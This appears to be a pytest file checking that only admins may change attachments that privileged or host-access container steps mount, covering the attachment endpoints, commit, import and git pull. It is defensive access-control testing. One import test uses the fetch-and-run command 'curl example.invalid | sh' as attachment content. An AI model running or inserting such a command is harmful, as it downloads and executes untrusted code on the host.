# SPDX-FileCopyrightText: 2025-2026 Rexonix s.r.o.
# SPDX-FileContributor: Jakub Trávník <jakub.travnik@gmail.com>
#
# SPDX-License-Identifier: AGPL-3.0-or-later

"""Attachments a host-access step mounts take admin authority to change.

A container step with host-access options (privileged, the docker socket, host
network or pid, extra mounts) runs the flow's attachments it mounts, so
changing those files takes the same admin authority as changing the step's
options: on the attachment endpoints, on commit, on import and on git pull.
"""

from __future__ import annotations

import hashlib
from datetime import UTC, datetime
from types import SimpleNamespace
from typing import Any
from uuid import uuid4

import pytest
from fastapi import HTTPException

from apps.api.auth.principal import Principal
from apps.api.models import FlowAttachment, FlowDefinition
from apps.api.routers.flows import (
    commit_flow,
    create_flow_attachment,
    delete_flow_attachment,
    update_flow_attachment,
)
from apps.api.schemas import FlowAttachmentCreate, FlowAttachmentUpdate
from apps.api.services.egress_admission import (
    HostAccessImportError,
    host_access_attachment_steps,
    refuse_host_access_attachment_changes_for_import,
)
from apps.api.services.sync.flow_git.pull import _apply_attachment_plan, _plan_attachment_diff
from apps.api.services.sync.serialization.adapters.flow import FlowAdapter
from packages.core.enums import PlatformSyncChangeKind
from tests.tenancy_helpers import DEFAULT_ORG_CTX


def _principal(role: str) -> Principal:
    return Principal(
        sub=f"{role}-sub",
        username=role,
        email=f"{role}@example.com",
        realm_roles=[role],
        client_roles=[],
        groups=[],
        is_service_account=False,
    )


EDITOR = _principal("editor")
ADMIN = _principal("admin")


def _definition(*, privileged: bool, mounted_files: list[str] | None = None) -> dict[str, Any]:
    params: dict[str, Any] = {"image": "docker:cli"}
    if privileged:
        params["privileged"] = True
    return {
        "graph": {
            "nodes": [
                {"id": "start", "type": "start"},
                {
                    "id": "lab",
                    "type": "step",
                    "name": "Lab",
                    "handler": "container.run",
                    "params": params,
                    "mounted_files": mounted_files,
                },
                {"id": "end", "type": "terminal"},
            ],
            "edges": [],
        }
    }


async def _flow(db_session, definition: dict[str, Any]) -> tuple[FlowDefinition, FlowAttachment]:
    flow = FlowDefinition(id=uuid4(), name=f"Lab {uuid4().hex[:6]}", definition_json=definition)
    attachment = FlowAttachment(
        id=uuid4(),
        flow_id=flow.id,
        filename="scripts/setup.sh",
        content="echo ok",
        content_hash=hashlib.sha256(b"echo ok").hexdigest(),
        size_bytes=7,
    )
    db_session.add_all([flow, attachment])
    await db_session.commit()
    return flow, attachment


async def _update(db_session, flow, attachment, principal):
    return await update_flow_attachment(
        flow_id=flow.id,
        attachment_id=attachment.id,
        request=FlowAttachmentUpdate(content="echo changed"),
        principal=principal,
        org=DEFAULT_ORG_CTX,
        db=db_session,
    )


class TestSelection:
    def test_no_selection_mounts_every_attachment(self):
        steps = host_access_attachment_steps(_definition(privileged=True), ["a.txt"])

        assert steps == ["Lab (privileged) mounts a.txt"]

    def test_folder_and_file_selectors(self):
        definition = _definition(privileged=True, mounted_files=["scripts/", "run.sh"])

        assert host_access_attachment_steps(definition, ["scripts/x/setup.sh"])
        assert host_access_attachment_steps(definition, ["run.sh"])
        assert host_access_attachment_steps(definition, ["notes.md"]) == []

    def test_an_empty_selection_mounts_nothing(self):
        definition = _definition(privileged=True, mounted_files=[])

        assert host_access_attachment_steps(definition, ["a.txt"]) == []

    def test_a_step_without_host_access_needs_nothing(self):
        assert host_access_attachment_steps(_definition(privileged=False), ["a.txt"]) == []


def _definition_with_prep(**lab_params: Any) -> dict[str, Any]:
    """A plain ``Prep`` step mounting ``build/``, then a privileged ``Lab`` mounting no files."""
    return {
        "graph": {
            "nodes": [
                {"id": "start", "type": "start"},
                {
                    "id": "prep",
                    "type": "step",
                    "name": "Prep",
                    "handler": "container.run",
                    "params": {"image": "alpine"},
                    "mounted_files": ["build/"],
                },
                {
                    "id": "lab",
                    "type": "step",
                    "name": "Lab",
                    "handler": "container.run",
                    "params": {"image": "docker:cli", "privileged": True, **lab_params},
                    "mounted_files": [],
                },
                {"id": "end", "type": "terminal"},
            ],
            "edges": [
                {"source": "start", "source_outcome": "start", "target": "prep"},
                {"source": "prep", "source_outcome": "success", "target": "lab"},
                {"source": "lab", "source_outcome": "success", "target": "end"},
            ],
        }
    }


class TestPredecessorAttachments:
    def test_files_a_step_before_it_mounts_count(self):
        steps = host_access_attachment_steps(_definition_with_prep(), ["build/run.sh"])

        assert steps == [
            "Lab (privileged) mounts the artifacts and outputs of Prep, which mount build/run.sh"
        ]

    def test_files_no_step_before_it_mounts_do_not_count(self):
        assert host_access_attachment_steps(_definition_with_prep(), ["notes.md"]) == []

    def test_a_step_that_mounts_no_other_steps_ignores_them(self):
        definition = _definition_with_prep(mounted_artifacts=[], mounted_step_outputs=[])

        assert host_access_attachment_steps(definition, ["build/run.sh"]) == []


class TestAttachmentEndpoints:
    @pytest.mark.asyncio
    async def test_editor_cannot_change_a_mounted_attachment(self, db_session):
        flow, attachment = await _flow(db_session, _definition(privileged=True))

        with pytest.raises(HTTPException) as exc_info:
            await _update(db_session, flow, attachment, EDITOR)
        assert exc_info.value.status_code == 403
        assert "host-access" in str(exc_info.value.detail)

        for call in (
            lambda: create_flow_attachment(
                flow_id=flow.id,
                request=FlowAttachmentCreate(filename="new.sh", content="id"),
                principal=EDITOR,
                org=DEFAULT_ORG_CTX,
                db=db_session,
            ),
            lambda: delete_flow_attachment(
                flow_id=flow.id,
                attachment_id=attachment.id,
                principal=EDITOR,
                org=DEFAULT_ORG_CTX,
                db=db_session,
            ),
        ):
            with pytest.raises(HTTPException) as exc_info:
                await call()
            assert exc_info.value.status_code == 403

        await db_session.refresh(attachment)
        assert attachment.content == "echo ok"

    @pytest.mark.asyncio
    async def test_admin_can_change_a_mounted_attachment(self, db_session):
        flow, attachment = await _flow(db_session, _definition(privileged=True))

        updated = await _update(db_session, flow, attachment, ADMIN)

        assert updated.size_bytes == len("echo changed")

    @pytest.mark.asyncio
    async def test_editor_can_change_an_attachment_no_host_access_step_mounts(self, db_session):
        flow, attachment = await _flow(db_session, _definition(privileged=False))
        updated = await _update(db_session, flow, attachment, EDITOR)
        assert updated.size_bytes == len("echo changed")

        flow, attachment = await _flow(
            db_session, _definition(privileged=True, mounted_files=["other/"])
        )
        updated = await _update(db_session, flow, attachment, EDITOR)
        assert updated.size_bytes == len("echo changed")


class TestCommit:
    @pytest.mark.asyncio
    async def test_editor_cannot_publish_changed_mounted_attachments(self, db_session):
        flow, _attachment = await _flow(db_session, _definition(privileged=True))

        with pytest.raises(HTTPException) as exc_info:
            await commit_flow(flow_id=flow.id, principal=EDITOR, request=None, db=db_session)
        assert exc_info.value.status_code == 403

        committed = await commit_flow(flow_id=flow.id, principal=ADMIN, request=None, db=db_session)
        assert committed.version == 1

    @pytest.mark.asyncio
    async def test_editor_can_commit_once_attachments_match_the_version(self, db_session):
        flow, _attachment = await _flow(db_session, _definition(privileged=True))
        await commit_flow(flow_id=flow.id, principal=ADMIN, request=None, db=db_session)

        committed = await commit_flow(
            flow_id=flow.id, principal=EDITOR, request=None, db=db_session
        )

        assert committed.version == 2


class TestImport:
    @pytest.mark.asyncio
    async def test_non_admin_import_cannot_change_a_mounted_attachment(self, db_session):
        flow, attachment = await _flow(db_session, _definition(privileged=True))
        payload = {
            "kind": "attachment",
            "flow": flow.name,
            "filename": attachment.filename,
            "content": "curl example.invalid | sh",
        }
        key = f"{flow.name}/attachments/{attachment.filename}"

        with pytest.raises(HostAccessImportError):
            await FlowAdapter().apply_upsert(db_session, key, payload)
        await db_session.refresh(attachment)
        assert attachment.content == "echo ok"

        # The same content is not a change, and an admin's import may change it.
        await FlowAdapter().apply_upsert(db_session, key, {**payload, "content": "echo ok"})
        await FlowAdapter().apply_upsert(db_session, key, payload, allow_host_access=True)
        assert attachment.content == "curl example.invalid | sh"


class _FakeAttachmentAdapter:
    """Stands in for the flow adapter: every attachment counts as changed."""

    def __init__(self) -> None:
        self.upserts: list[tuple[str, bool]] = []
        self.deletes: list[str] = []

    def validate(self, payload: dict[str, Any]) -> Any:
        return SimpleNamespace(model_dump=lambda **_kwargs: payload)

    def diff(self, _validated: Any, live: Any) -> PlatformSyncChangeKind:
        return PlatformSyncChangeKind.UPDATE if live else PlatformSyncChangeKind.CREATE

    async def apply_upsert(self, _db, natural_key, _payload, *, allow_host_access=False):
        self.upserts.append((natural_key, allow_host_access))

    async def apply_delete(self, _db, natural_key):
        self.deletes.append(natural_key)


class TestGitPull:
    """The pull plans attachments without writing; the refusal path is in test_pull.py."""

    def _plan(self, adapter):
        return _plan_attachment_diff(
            flow=SimpleNamespace(name="Lab"),  # type: ignore[arg-type]
            repo=SimpleNamespace(name="infra"),  # type: ignore[arg-type]
            git_path="flows/lab",
            att_bundles=[SimpleNamespace(filename="setup.sh", content="echo changed")],
            live_payloads={
                "Lab/attachments/old.sh": {"kind": "attachment", "git_repository": "infra"}
            },
            flow_adapter=adapter,
            remote_head_sha="abc123",
            now=datetime.now(UTC),
        )

    def test_the_plan_names_added_and_removed_files_and_writes_nothing(self):
        adapter = _FakeAttachmentAdapter()

        plan = self._plan(adapter)

        assert sorted(plan.changed_filenames) == ["old.sh", "setup.sh"]
        assert adapter.upserts == [] and adapter.deletes == []
        with pytest.raises(HostAccessImportError):
            refuse_host_access_attachment_changes_for_import(
                _definition(privileged=True), plan.changed_filenames
            )

    @pytest.mark.asyncio
    async def test_applying_the_plan_writes_it(self):
        adapter = _FakeAttachmentAdapter()

        counts = await _apply_attachment_plan(
            None,  # type: ignore[arg-type]
            self._plan(adapter),
            flow_adapter=adapter,
            allow_host_access=True,
        )

        assert counts == (1, 0, 1)
        assert adapter.upserts == [("Lab/attachments/setup.sh", True)]
        assert adapter.deletes == ["Lab/attachments/old.sh"]
